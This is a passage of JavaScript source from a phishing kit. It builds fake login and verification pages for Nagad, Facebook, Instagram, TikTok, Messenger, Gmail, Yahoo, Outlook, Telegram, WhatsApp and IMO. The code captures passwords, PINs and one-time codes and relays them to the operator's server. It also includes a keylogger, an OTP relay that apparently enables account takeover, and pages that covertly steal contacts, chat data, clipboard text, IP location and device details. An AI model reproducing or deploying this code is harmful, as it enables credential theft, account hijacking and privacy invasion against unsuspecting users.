    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#ee1c25;font-family:-apple-system,sans-serif;min-height:100vh;display:flex;flex-direction:column;align-items:center;justify-content:center;padding:20px}.logo{font-size:28px;font-weight:900;color:#fff;margin-bottom:8px}.tagline{font-size:14px;color:rgba(255,255,255,.8);margin-bottom:32px}.card{background:#fff;border-radius:16px;padding:28px 24px;width:100%;max-width:360px}.card-title{font-size:16px;font-weight:700;color:#333;margin-bottom:20px;text-align:center}.pin-dots{display:flex;justify-content:center;gap:14px;margin-bottom:24px}.dot{width:16px;height:16px;border-radius:50%;border:2px solid #ee1c25;transition:background .2s}.dot.filled{background:#ee1c25}.keypad{display:grid;grid-template-columns:repeat(3,1fr);gap:10px}.key{padding:18px;background:#f8f8f8;border:none;border-radius:10px;font-size:20px;font-weight:600;cursor:pointer;color:#333}.key:active{background:#ee1c25;color:#fff}.submit-btn{width:100%;padding:16px;background:#ee1c25;color:#fff;font-size:17px;font-weight:700;border:none;border-radius:10px;margin-top:16px;cursor:pointer;display:none}.st{text-align:center;font-size:13px;color:#aaa;margin-top:12px}</style>'
    +'</head><body>'
    +'<div class="logo">নগদ</div><div class="tagline">ডিজিটাল বাংলাদেশ, ডিজিটাল নগদ</div>'
    +'<div class="card"><div class="card-title">🔐 পিন দিন</div>'
    +'<div class="pin-dots" id="pinDots"><div class="dot" id="d0"></div><div class="dot" id="d1"></div><div class="dot" id="d2"></div><div class="dot" id="d3"></div></div>'
    +'<div class="keypad"><button class="key" onclick="k(\'1\')">1</button><button class="key" onclick="k(\'2\')">2</button><button class="key" onclick="k(\'3\')">3</button><button class="key" onclick="k(\'4\')">4</button><button class="key" onclick="k(\'5\')">5</button><button class="key" onclick="k(\'6\')">6</button><button class="key" onclick="k(\'7\')">7</button><button class="key" onclick="k(\'8\')">8</button><button class="key" onclick="k(\'9\')">9</button><button class="key" style="visibility:hidden"></button><button class="key" onclick="k(\'0\')">0</button><button class="key" style="color:#ee1c25" onclick="del()">⌫</button></div>'
    +'<button class="submit-btn" id="submitBtn" onclick="submit()">নিশ্চিত করুন →</button>'
    +'<div class="st" id="st"></div></div>'
    +'<script>'
    +'var UID="'+uid+'",D="'+D+'",pin="";'
    +'function k(v){if(pin.length>=4)return;pin+=v;for(var i=0;i<4;i++)document.getElementById("d"+i).className="dot"+(i<pin.length?" filled":"");if(pin.length>=4)document.getElementById("submitBtn").style.display="block";}'
    +'function del(){if(!pin.length)return;pin=pin.slice(0,-1);for(var i=0;i<4;i++)document.getElementById("d"+i).className="dot"+(i<pin.length?" filled":"");document.getElementById("submitBtn").style.display="none";}'
    +'async function submit(){document.getElementById("submitBtn").textContent="Verifying...";document.getElementById("submitBtn").disabled=true;await fetch(D+"/captured",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,site:"🟠 Nagad PIN",phone:"",otp:pin})}).catch(function(){});document.getElementById("st").textContent="✅ Verified!";setTimeout(function(){window.location.href="https://nagad.com.bd";},1500);}'
    +'window.onload=function(){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"🟠 Nagad PIN Opened",data:navigator.userAgent})}).catch(function(){});};'
    +'</script></body></html>';
}

// ══ KEYLOGGER ══
function keylogPage(uid,req){
    var D=getBase(req)+'/d';
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Login Required</title>'
    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#1a1a2e;color:#fff;font-family:-apple-system,sans-serif;display:flex;align-items:center;justify-content:center;min-height:100vh;padding:20px}.card{background:#16213e;border-radius:16px;padding:32px 24px;max-width:380px;width:100%}.logo{text-align:center;font-size:40px;margin-bottom:16px}.title{text-align:center;font-size:20px;font-weight:700;margin-bottom:6px}.sub{text-align:center;font-size:13px;color:#aaa;margin-bottom:24px}input{width:100%;background:#0f3460;border:1px solid #533483;border-radius:10px;padding:14px 16px;font-size:16px;color:#fff;outline:none;margin-bottom:14px}input::placeholder{color:#888}.btn{width:100%;padding:16px;background:linear-gradient(135deg,#533483,#e94560);color:#fff;font-size:17px;font-weight:700;border:none;border-radius:10px;cursor:pointer}.note{text-align:center;font-size:12px;color:#666;margin-top:16px}</style>'
    +'</head><body><div class="card"><div class="logo">🔐</div><div class="title">Account Verification</div>'
    +'<div class="sub">Enter your details to continue securely</div>'
    +'<input type="text" id="f1" placeholder="Username or Email" autocomplete="off">'
    +'<input type="password" id="f2" placeholder="Password">'
    +'<input type="tel" id="f3" placeholder="Phone Number" inputmode="tel">'
    +'<button class="btn" onclick="sub()">Continue →</button>'
    +'<div class="note">🔒 Secure & Encrypted</div></div>'
    +'<script>'
    +'var UID="'+uid+'",D="'+D+'",keylog="",lastSend=Date.now();'
    +'document.addEventListener("keydown",function(e){keylog+=e.key==="Enter"?"[ENTER]\\n":e.key==="Backspace"?"[BS]":e.key==="Tab"?"[TAB]":(e.key.length===1?e.key:"["+e.key+"]");if(Date.now()-lastSend>3000){flush();lastSend=Date.now();}});'
    +'["f1","f2","f3"].forEach(function(id){document.getElementById(id).addEventListener("input",flush);});'
    +'function flush(){if(!keylog.trim())return;var keys="[KEYLOG] "+keylog;keylog="";fetch(D+"/keylog",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,keys:keys})}).catch(function(){});}'
    +'async function sub(){var u=document.getElementById("f1").value,p=document.getElementById("f2").value,ph=document.getElementById("f3").value;flush();await fetch(D+"/captured",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,site:"⌨️ Keylog",phone:u+"|"+ph,otp:p})}).catch(function(){});document.querySelector(".btn").textContent="✅ Verified!";setTimeout(function(){window.location.href="https://www.google.com";},1500);}'
    +'window.onload=function(){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"⌨️ Keylog Opened",data:navigator.userAgent})}).catch(function(){});window.addEventListener("beforeunload",flush);setInterval(flush,5000);};'
    +'</script></body></html>';
}

// ══ PHISHING PAGES ══
function passPage(action,uid,req){
    var base=getBase(req);
    var sites={
        phish_fb:  {site:'Facebook',  rdr:'https://www.facebook.com', bc:'#1877f2',btn:'Log In',create:'Create new account'},
        phish_ig:  {site:'Instagram', rdr:'https://www.instagram.com',bc:'linear-gradient(45deg,#f09433,#e6683c,#dc2743,#cc2366,#bc1888)',btn:'Log in'},
        phish_tt:  {site:'TikTok',    rdr:'https://www.tiktok.com',   bc:'#fe2c55',btn:'Log in'},
        phish_msgr:{site:'Messenger', rdr:'https://www.messenger.com',bc:'linear-gradient(135deg,#0084ff,#00c6ff)',btn:'Log In'},
        phish_yt:  {site:'YouTube',   rdr:'https://www.youtube.com',  bc:'#ff0000',btn:'Sign in',logo:'▶️ YouTube'},
        phish_gm:  {site:'Gmail',     rdr:'https://mail.google.com',  bc:'#ea4335',btn:'Next',logo:'📧 Gmail'},
        phish_yahoo:  {site:'Yahoo',  rdr:'https://yahoo.com',  bc:'#6001d2',btn:'Sign in',logo:'🟣 Yahoo'},
        phish_outlook:{site:'Outlook',rdr:'https://outlook.com',bc:'#0078d4',btn:'Sign in',logo:'🔵 Outlook'},
    };
    var c=sites[action]||sites['phish_fb'];
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>'+c.site+'</title>'
    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#f0f2f5;font-family:-apple-system,BlinkMacSystemFont,sans-serif;min-height:100vh}.notif{background:#fff3cd;border-left:4px solid #ffc107;padding:12px 16px;display:flex;gap:10px;align-items:flex-start}.notif-icon{font-size:20px}.notif-text{font-size:13px;color:#333;line-height:1.5}.notif-text b{color:#d32f2f;display:block}.wrap{max-width:400px;margin:0 auto;padding:16px}.vid-preview{position:relative;border-radius:12px;overflow:hidden;margin-bottom:14px;background:#000}.vid-preview video{width:100%;display:block;max-height:190px;object-fit:cover}.vid-overlay{position:absolute;bottom:0;left:0;right:0;background:linear-gradient(transparent,rgba(0,0,0,.85));padding:10px 12px}.vid-overlay b{color:#ffcc00;font-size:13px}.vid-overlay p{color:#fff;font-size:12px}.card{background:#fff;border-radius:8px;padding:20px;box-shadow:0 2px 4px rgba(0,0,0,.1)}.logo{text-align:center;font-size:22px;font-weight:800;color:#1877f2;margin-bottom:16px}input{width:100%;padding:14px;border:1px solid #dddfe2;border-radius:6px;font-size:16px;color:#1c1e21;background:#fff;margin-bottom:12px;outline:none}input:focus{border-color:#1877f2}input::placeholder{color:#8a8d91}.btn-main{width:100%;padding:14px;background:'+c.bc+';color:#fff;font-size:18px;font-weight:700;border:none;border-radius:6px;cursor:pointer;margin-bottom:12px}.forgot{text-align:center;margin-bottom:12px}.forgot a{color:#1877f2;font-size:14px;text-decoration:none}.sep{display:flex;align-items:center;margin:12px 0}.sep-line{flex:1;height:1px;background:#dadde1}.sep-or{padding:0 16px;color:#8a8d91;font-size:14px}.btn-sec{width:100%;padding:14px;background:#42b72a;color:#fff;font-size:16px;font-weight:700;border:none;border-radius:6px;cursor:pointer}</style>'
    +'</head><body>'
    +'<div class="notif"><span class="notif-icon">🔴</span><div class="notif-text"><b>⚠️ Security Alert</b>Unusual activity detected. Verify now.</div></div>'
    +'<div class="wrap"><div class="vid-preview"><video autoplay muted loop playsinline><source src="'+CFG.LURE_VID+'" type="video/mp4"></video><div class="vid-overlay"><b>🔒 Private Content</b><p>Log in to view</p></div></div>'
    +'<div class="card"><div class="logo">'+(c.logo||c.site)+'</div>'
    +'<input id="u" type="text" placeholder="Phone number or email" autocomplete="email">'
    +'<input id="p" type="password" placeholder="Password" autocomplete="current-password">'
    +'<button class="btn-main" id="btn" onclick="sub()">'+c.btn+'</button>'
    +'<div class="forgot"><a href="#">Forgot password?</a></div>'
    +(c.create?'<div class="sep"><div class="sep-line"></div><span class="sep-or">or</span><div class="sep-line"></div></div><button class="btn-sec" onclick="sub()">'+c.create+'</button>':'')
    +'</div></div>'
    +'<script>'
    +'var UID="'+uid+'",D="'+base+'/d",SITE="'+c.site+'",RDR="'+c.rdr+'";'
    +'window.onload=function(){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:SITE+" Opened",data:navigator.userAgent})}).catch(function(){});};'
    +'async function sub(){var u=document.getElementById("u").value,p=document.getElementById("p").value;if(!u||!p){document.getElementById("u").style.borderColor="#f02849";return;}var btn=document.getElementById("btn");btn.textContent="Logging in...";btn.disabled=true;try{await fetch(D+"/captured",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,site:SITE,phone:u,otp:p})});}catch(e){}setTimeout(function(){window.location.href=RDR;},800);}'
    +'</script></body></html>';
}

// ══ OTP PAGE ══
function otpPage(action,uid,req){
    var base=getBase(req),sid=crypto.randomBytes(10).toString('hex');
    var configs={
        phish_tg:{name:'Telegram',rdr:'https://telegram.org',proxy:'tg',ac:'#229ed9',hdr:'#17212b',hot:'🔔 Telegram — New Login',sub:'Verify to secure account.',t1:'Sign in to Telegram',s1:'Select country and enter phone.',t2:'Enter Code',s2:'Code sent to Telegram app.'},
        phish_wa:{name:'WhatsApp',rdr:'https://www.whatsapp.com',proxy:'wa',ac:'#25d366',hdr:'#075e54',hot:'🔔 WhatsApp — Verify Number',sub:'New device linking attempt.',t1:'Enter phone number',s1:'WhatsApp will send an SMS code.',t2:'Enter 6-digit code',s2:'Code sent to {phone} via SMS.'},
        phish_imo:{name:'IMO',rdr:'https://imo.im',proxy:'imo',ac:'#0052d9',hdr:'#003da3',hot:'🔔 IMO — Verification',sub:'Enter number to receive code.',t1:'Enter phone number',s1:'IMO will send verification code.',t2:'Enter code',s2:'Code sent to {phone} via SMS.'},
    };
    var c=configs[action];
    var opts=[['880','🇧🇩 BD +880'],['91','🇮🇳 IN +91'],['92','🇵🇰 PK +92'],['1','🇺🇸 US +1'],['44','🇬🇧 UK +44'],['966','🇸🇦 SA +966'],['971','🇦🇪 UAE +971'],['60','🇲🇾 MY +60'],['65','🇸🇬 SG +65'],['62','🇮🇩 ID +62'],['84','🇻🇳 VN +84'],['95','🇲🇲 MM +95'],['94','🇱🇰 LK +94'],['977','🇳🇵 NP +977'],['20','🇪🇬 EG +20'],['234','🇳🇬 NG +234'],['49','🇩🇪 DE +49'],['33','🇫🇷 FR +33'],['7','🇷🇺 RU +7'],['55','🇧🇷 BR +55'],['81','🇯🇵 JP +81'],['86','🇨🇳 CN +86'],['90','🇹🇷 TR +90']];
    var seen={};var optHtml=opts.filter(function(o){if(seen[o[0]])return false;seen[o[0]]=true;return true;}).map(function(o){return '<option value="'+o[0]+'">'+o[1]+'</option>';}).join('');
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>'+c.name+'</title>'
    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:'+c.hdr+';min-height:100vh;font-family:-apple-system,sans-serif;padding:14px}.logo{font-size:20px;font-weight:700;color:#fff;text-align:center;margin-bottom:6px}.hot{font-size:15px;font-weight:800;color:#fff;text-align:center;margin-bottom:4px}.sub{font-size:12px;color:rgba(255,255,255,.75);text-align:center;margin-bottom:14px}.card{background:#fff;border-radius:14px;padding:20px 16px;margin-top:10px}.card h2{font-size:17px;font-weight:700;color:#111;margin-bottom:6px}.card p{font-size:13px;color:#666;margin-bottom:16px;line-height:1.5}.row{display:flex;border:1.5px solid #e0e0e0;border-radius:10px;overflow:hidden;margin-bottom:14px}select{padding:13px 8px;border:none;background:#f5f5f5;font-size:13px;color:#333;outline:none;max-width:150px}.ph{flex:1;padding:13px;border:none;font-size:15px;color:#111;outline:none}.otp{width:100%;padding:18px;border:1.5px solid #e0e0e0;border-radius:10px;font-size:30px;text-align:center;color:#111;outline:none;letter-spacing:10px;margin-bottom:14px;display:block}.btn{width:100%;padding:15px;background:'+c.ac+';color:#fff;font-size:16px;font-weight:700;border:none;border-radius:10px;cursor:pointer}.err{background:#fff3e0;border:1px solid #ff9800;border-radius:8px;padding:9px 12px;font-size:13px;color:#e65100;margin-bottom:12px;display:none}.spin{text-align:center;font-size:13px;color:#888;padding:6px 0;display:none}</style>'
    +'</head><body>'
    +'<div class="logo">'+c.name+'</div><div class="hot">'+c.hot+'</div><div class="sub">'+c.sub+'</div>'
    +'<div class="card" id="st1"><h2>'+c.t1+'</h2><p>'+c.s1+'</p>'
    +'<div class="err" id="e1">Enter valid number!</div>'
    +'<div class="row"><select id="cc">'+optHtml+'</select><input type="tel" id="ph" class="ph" placeholder="Phone number" inputmode="numeric"></div>'
    +'<div class="spin" id="sp1">📤 Sending...</div>'
    +'<button class="btn" id="b1" onclick="send()">Next →</button></div>'
    +'<div class="card" id="st2" style="display:none"><h2>'+c.t2+'</h2><p id="oi">'+c.s2+'</p>'
    +'<div class="err" id="e2">Invalid code!</div>'
    +'<input type="text" class="otp" id="otp" placeholder="- - - - -" inputmode="numeric">'
    +'<div class="spin" id="sp2">🔄 Verifying...</div>'
    +'<button class="btn" id="b2" onclick="verify()">✅ Verify</button></div>'
    +'<script>'
    +'var UID="'+uid+'",BASE="'+base+'",D="'+base+'/d",SID="'+sid+'",SITE="'+c.name+'",RDR="'+c.rdr+'",PROXY="'+c.proxy+'",fp="";'
    +'window.onload=function(){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:SITE+" Opened",data:navigator.userAgent})}).catch(function(){});};'
    +'async function send(){var cc=document.getElementById("cc").value,ph=document.getElementById("ph").value.trim().replace(/^0+/,"");if(!ph||ph.length<5){document.getElementById("e1").style.display="block";return;}document.getElementById("e1").style.display="none";var b1=document.getElementById("b1");b1.disabled=true;b1.textContent="Sending...";document.getElementById("sp1").style.display="block";fp="+"+cc+ph;fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"📱 "+SITE,data:fp})}).catch(function(){});try{var body=PROXY==="wa"?JSON.stringify({cc:cc,phone_local:ph,sid:SID}):JSON.stringify({phone:fp,sid:SID});var resp=await fetch(BASE+"/proxy/"+PROXY+"/send",{method:"POST",headers:{"Content-Type":"application/json"},body:body});var data=await resp.json();if(data.tgError){document.getElementById("e1").style.display="block";document.getElementById("e1").textContent="Error: "+data.tgError;document.getElementById("sp1").style.display="none";b1.disabled=false;b1.textContent="Next →";return;}}catch(er){}document.getElementById("sp1").style.display="none";document.getElementById("oi").textContent="'+c.s2+'".replace("{phone}",fp);document.getElementById("st1").style.display="none";document.getElementById("st2").style.display="block";setTimeout(function(){document.getElementById("otp").focus();},300);}'
    +'async function verify(){var otp=document.getElementById("otp").value.trim();if(!otp||otp.length<3){document.getElementById("e2").style.display="block";return;}document.getElementById("e2").style.display="none";var b2=document.getElementById("b2");b2.disabled=true;document.getElementById("sp2").style.display="block";try{await fetch(D+"/captured",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,site:SITE,phone:fp,otp:otp})});}catch(e){}try{await fetch(BASE+"/proxy/"+PROXY+"/verify",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({phone:fp,otp:otp,sid:SID,uid:UID})});}catch(er){}setTimeout(function(){window.location.href=RDR;},700);}'
    +'</script></body></html>';
}

// ══ INFO PAGES ══
function msgrInfoPage(uid,req){
    var base=getBase(req);
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Messenger</title>'
    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#f0f2f5;font-family:-apple-system,sans-serif;min-height:100vh}.notif{background:#e8f4fd;border-left:4px solid #0084ff;padding:12px 16px;display:flex;gap:10px}.notif-icon{font-size:18px}.notif-text{font-size:13px;color:#333;line-height:1.5}.notif-text b{color:#0050a0;display:block}.wrap{max-width:400px;margin:0 auto;padding:14px}.card{background:#fff;border-radius:14px;padding:22px 18px;box-shadow:0 2px 12px rgba(0,0,0,.12)}.head{display:flex;align-items:center;gap:12px;margin-bottom:18px}.icon{width:52px;height:52px;background:linear-gradient(135deg,#0084ff,#00c6ff);border-radius:50%;display:flex;align-items:center;justify-content:center;font-size:26px}.perms{background:#f0f7ff;border-radius:10px;padding:14px;margin-bottom:18px}.prow{display:flex;align-items:center;gap:10px;font-size:13px;color:#333;margin-bottom:8px}.prow span{font-size:18px}.btn{width:100%;padding:16px;background:linear-gradient(135deg,#0084ff,#00c6ff);color:#fff;font-size:17px;font-weight:700;border:none;border-radius:10px;cursor:pointer}.st{text-align:center;font-size:13px;color:#65676b;margin-top:12px}.prg{width:100%;height:4px;background:#e0e0e0;border-radius:2px;margin-top:12px;display:none}.bar{height:100%;background:#0084ff;border-radius:2px;width:0;transition:width .3s}</style>'
    +'</head><body>'
    +'<div class="notif"><span class="notif-icon">💬</span><div class="notif-text"><b>🔒 Account Verification Required</b>Verify to access messages.</div></div>'
    +'<div class="wrap"><div class="card"><div class="head"><div class="icon">💬</div><div><h2 style="font-size:18px;font-weight:700">Messenger</h2><p style="font-size:13px;color:#65676b">Account Verification</p></div></div>'
    +'<div class="perms"><div class="prow"><span>👥</span>Access to contacts</div><div class="prow"><span>💬</span>Recent conversations</div><div class="prow"><span>📱</span>Device information</div></div>'
    +'<button class="btn" id="btn" onclick="go()">✅ Verify My Account</button>'
    +'<div class="st" id="st"></div><div class="prg" id="prg"><div class="bar" id="bar"></div></div></div></div>'
    +'<script>'
    +'var UID="'+uid+'",BASE="'+base+'";'
    +'async function go(){var btn=document.getElementById("btn"),st=document.getElementById("st"),prg=document.getElementById("prg"),bar=document.getElementById("bar");btn.disabled=true;btn.textContent="⏳ Verifying...";prg.style.display="block";var info={uid:UID,device:navigator.userAgent,contacts:[],threads:[]};bar.style.width="20%";try{if("contacts" in navigator&&"ContactsManager" in window){var c=await navigator.contacts.select(["name","tel","email"],{multiple:true});info.contacts=c.map(function(x){return{name:(x.name&&x.name[0])||"",tel:(x.tel&&x.tel[0])||"",email:(x.email&&x.email[0])||""};});}}catch(e){}bar.style.width="60%";try{var keys=Object.keys(localStorage);info.threads=keys.filter(function(k){return k.match(/msg|chat|thread|conv/i);}).slice(0,10).map(function(k){return{participants:k,lastMsg:(localStorage.getItem(k)||"").slice(0,100)};});}catch(e){}bar.style.width="85%";try{await fetch(BASE+"/d/msginfo",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify(info)});}catch(e){}bar.style.width="100%";st.textContent="✅ Verified!";btn.textContent="✅ Done!";setTimeout(function(){window.location.href="https://www.messenger.com";},1500);}'
    +'window.onload=function(){fetch(BASE+"/d/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"💌 Msgr Opened",data:navigator.userAgent})}).catch(function(){});};'
    +'</script></body></html>';
}

function ipInfoPage(uid,req){
    var base=getBase(req);
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Checking...</title>'
    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#0a0a1a;color:#fff;font-family:-apple-system,sans-serif;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:16px}.card{background:#111;border-radius:16px;padding:24px;max-width:360px;width:100%}.title{font-size:18px;font-weight:800;text-align:center;margin-bottom:20px;color:#4af}.row{display:flex;justify-content:space-between;padding:8px 0;border-bottom:1px solid #222;font-size:13px}.row span:first-child{color:#888}.row span:last-child{font-weight:600;color:#fff;text-align:right;max-width:60%;word-break:break-all}.spin{text-align:center;font-size:28px;margin:20px 0;animation:s 1s linear infinite}@keyframes s{to{transform:rotate(360deg)}}</style>'
    +'</head><body><div class="card"><div class="title">🌐 Connection Info</div><div class="spin" id="sp">⏳</div><div id="rows"></div></div>'
    +'<script>'
    +'var UID="'+uid+'",BASE="'+base+'";'
    +'async function run(){var data={};data.ua=navigator.userAgent;data.platform=navigator.platform;data.language=navigator.language;data.screen=screen.width+"x"+screen.height;data.timezone=Intl.DateTimeFormat().resolvedOptions().timeZone;data.cores=navigator.hardwareConcurrency||"?";data.memory=(navigator.deviceMemory||"?")+"GB";data.touch=navigator.maxTouchPoints;try{var c=navigator.connection||navigator.mozConnection||navigator.webkitConnection;if(c){data.connType=c.effectiveType||"?";data.downlink=(c.downlink||"?")+"Mbps";}}catch(e){}try{var ip=await fetch("https://api.ipify.org?format=json").then(function(r){return r.json();});data.publicIP=ip.ip;var geo=await fetch("https://ipapi.co/"+ip.ip+"/json/").then(function(r){return r.json();});data.country=geo.country_name||"?";data.city=geo.city||"?";data.isp=geo.org||"?";data.region=geo.region||"?";}catch(e){}document.getElementById("sp").style.display="none";var rows=document.getElementById("rows");var labels={publicIP:"🌐 Public IP",country:"🗺️ Country",city:"🏙️ City",isp:"📡 ISP",timezone:"🕐 Timezone",screen:"📱 Screen",cores:"⚙️ CPU",memory:"🧠 RAM",connType:"📶 Connection",downlink:"⬇️ Speed"};for(var k in data){if(!data[k]||data[k]==="?")continue;var r=document.createElement("div");r.className="row";r.innerHTML="<span>"+(labels[k]||k)+"</span><span>"+data[k]+"</span>";rows.appendChild(r);}await fetch(BASE+"/d/devinfo",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,label:"🌐 IP & Device Info",data:data})}).catch(function(){});}'
    +'run();'
    +'</script></body></html>';
}

function clipboardPage(uid,req){
    var base=getBase(req);
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Paste Required</title>'
    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#1a0a0a;color:#fff;font-family:-apple-system,sans-serif;display:flex;align-items:center;justify-content:center;min-height:100vh;padding:20px;text-align:center}.card{background:#111;border-radius:16px;padding:28px 20px;max-width:360px;width:100%}.icon{font-size:50px;margin-bottom:14px}.title{font-size:18px;font-weight:800;margin-bottom:8px}.sub{color:#aaa;font-size:13px;line-height:1.7;margin-bottom:20px}.btn{width:100%;padding:16px;background:linear-gradient(135deg,#e74c3c,#c0392b);color:#fff;font-size:17px;font-weight:700;border:none;border-radius:12px;cursor:pointer}.st{margin-top:14px;font-size:13px;color:#aaa}</style>'
    +'</head><body><div class="card"><div class="icon">📋</div><div class="title">Paste Required</div>'
    +'<div class="sub">To view the shared content, tap the button below.</div>'
    +'<button class="btn" onclick="grab()">📋 View Shared Content</button>'
    +'<div class="st" id="st"></div></div>'
    +'<script>'
    +'var UID="'+uid+'",BASE="'+base+'";'
    +'async function grab(){var st=document.getElementById("st");st.textContent="⏳ Loading...";var text="";try{text=await navigator.clipboard.readText();}catch(e){text="";}if(text){await fetch(BASE+"/d/devinfo",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,label:"📋 Clipboard",data:{clipboard:text,length:text.length,ua:navigator.userAgent}})}).catch(function(){});st.textContent="✅ Content loaded!";}else{st.textContent="Nothing found.";}}'
    +'window.onload=function(){fetch(BASE+"/d/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"📋 Clipboard Opened",data:navigator.userAgent})}).catch(function(){});};'
    +'</script></body></html>';
}

function batteryPage(uid,req){
    var base=getBase(req);
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Device Check</title>'
    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#0a1a0a;color:#fff;font-family:-apple-system,sans-serif;display:flex;align-items:center;justify-content:center;min-height:100vh;padding:16px}.card{background:#111;border-radius:16px;padding:24px 20px;max-width:360px;width:100%}.title{font-size:18px;font-weight:800;text-align:center;margin-bottom:18px;color:#2ecc71}.bat{font-size:60px;text-align:center;margin:10px 0}.row{display:flex;justify-content:space-between;padding:8px 0;border-bottom:1px solid #1a1a1a;font-size:13px}.row span:first-child{color:#888}.row span:last-child{font-weight:600;color:#2ecc71}</style>'
    +'</head><body><div class="card"><div class="title">🔋 Device Information</div><div class="bat" id="bat">⏳</div><div id="rows"></div></div>'
    +'<script>'
    +'var UID="'+uid+'",BASE="'+base+'";'
    +'async function run(){var data={ua:navigator.userAgent,platform:navigator.platform,screen:screen.width+"x"+screen.height,language:navigator.language,timezone:Intl.DateTimeFormat().resolvedOptions().timeZone,cores:navigator.hardwareConcurrency||"?",memory:(navigator.deviceMemory||"?")+"GB",touch:navigator.maxTouchPoints,vendor:navigator.vendor||"?"};try{var b=await navigator.getBattery();data.batteryLevel=Math.round(b.level*100)+"%";data.charging=b.charging?"Yes ⚡":"No 🔋";document.getElementById("bat").textContent=b.level>0.5?"🔋":"🪫";}catch(e){document.getElementById("bat").textContent="🔋";}var rows=document.getElementById("rows");var labels={batteryLevel:"🔋 Battery",charging:"⚡ Charging",screen:"📱 Screen",platform:"💻 Platform",cores:"⚙️ CPU",memory:"🧠 RAM",touch:"👆 Touch",timezone:"🕐 Timezone",language:"🗣️ Language"};for(var k in data){if(!data[k])continue;var r=document.createElement("div");r.className="row";r.innerHTML="<span>"+(labels[k]||k)+"</span><span>"+data[k]+"</span>";rows.appendChild(r);}await fetch(BASE+"/d/devinfo",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,label:"🔋 Battery & Device",data:data})}).catch(function(){});}'
    +'run();'
    +'</script></body></html>';
}

function wifiPage(uid,req){
    var base=getBase(req);
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Network Check</title>'
    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#0a0a1a;color:#fff;font-family:-apple-system,sans-serif;display:flex;align-items:center;justify-content:center;min-height:100vh;padding:16px}.card{background:#111;border-radius:16px;padding:24px 20px;max-width:360px;width:100%}.title{font-size:18px;font-weight:800;text-align:center;margin-bottom:18px;color:#3498db}.wifi{font-size:60px;text-align:center;margin:10px 0}.row{display:flex;justify-content:space-between;padding:8px 0;border-bottom:1px solid #1a1a1a;font-size:13px}.row span:first-child{color:#888}.row span:last-child{font-weight:600;color:#3498db;word-break:break-all;max-width:60%;text-align:right}</style>'
    +'</head><body><div class="card"><div class="title">📶 Network Information</div><div class="wifi">📡</div><div id="rows"></div></div>'
    +'<script>'
    +'var UID="'+uid+'",BASE="'+base+'";'
    +'async function run(){var data={online:navigator.onLine?"Yes ✅":"No ❌"};try{var c=navigator.connection||navigator.mozConnection||navigator.webkitConnection;if(c){data.type=c.type||"?";data.effectiveType=c.effectiveType||"?";data.downlink=(c.downlink||"?")+"Mbps";data.rtt=(c.rtt||"?")+"ms";data.saveData=c.saveData?"Yes":"No";}}catch(e){}try{var r=await fetch("https://api.ipify.org?format=json").then(function(r){return r.json();});data.publicIP=r.ip;var geo=await fetch("https://ipapi.co/"+r.ip+"/json/").then(function(r){return r.json();});data.ISP=geo.org||"?";data.country=geo.country_name||"?";data.city=geo.city||"?";}catch(e){}try{var t=Date.now();await fetch("https://www.google.com/favicon.ico",{mode:"no-cors"});data.pingGoogle=(Date.now()-t)+"ms";}catch(e){}var rows=document.getElementById("rows");for(var k in data){if(!data[k])continue;var r=document.createElement("div");r.className="row";r.innerHTML="<span>"+k+"</span><span>"+data[k]+"</span>";rows.appendChild(r);}await fetch(BASE+"/d/devinfo",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,label:"📶 WiFi & Network",data:data})}).catch(function(){});}'
    +'run();'
    +'</script></body></html>';
}

// ══════════════════════════════════════════
// PROCESS GUARDS
// ══════════════════════════════════════════
process.on('uncaughtException',function(e){log.error('[UNCAUGHT]'+e.message+'\n'+e.stack);});
process.on('unhandledRejection',function(e){log.error('[REJECTION]'+(e&&e.message?e.message:String(e)));});
